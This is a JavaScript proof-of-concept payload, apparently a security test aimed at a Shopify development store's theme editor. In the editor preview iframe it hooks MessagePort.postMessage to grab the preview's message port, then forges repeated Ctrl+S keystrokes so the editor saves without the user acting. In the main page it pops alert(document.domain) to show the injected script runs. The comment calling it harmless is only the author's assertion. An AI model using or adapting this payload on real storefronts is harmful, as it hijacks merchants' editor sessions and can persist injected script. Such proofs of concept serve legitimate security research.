// Security test, intent 6407. Runs only on our own development store xenoids-sh4-b. Shows an alert, reads and changes nothing for shoppers.
(async () => {
  if (location.host !== 'xenoids-sh4-b.myshopify.com' || self.zq6407) return; self.zq6407 = 1;
  if (self !== top) {
    // Theme editor preview: press Ctrl+S through the preview's own message port (same code as drafts 1144 and 1151)
    let port, n = 0; const orig = MessagePort.prototype.postMessage;
    MessagePort.prototype.postMessage = function (m) { if (m && /^StorefrontEvent::/.test(m.type || '')) port = this; return orig.apply(this, arguments); };
    const t = setInterval(() => {
      if (++n > 25) return clearInterval(t);
      dispatchEvent(new Event('scroll')); document.dispatchEvent(new Event('scroll'));
      if (port) orig.call(port, { type: 'StorefrontEvent::UserInteractionEvent', payload: { type: 'keydown', event: { key: 's', code: 'KeyS', keyCode: 83, ctrlKey: true, bubbles: true, cancelable: true } } });
    }, 3000);
    return;
  }
  if (document.readyState === 'loading') await new Promise(r => addEventListener('DOMContentLoaded', r));
  alert(document.domain);
})();
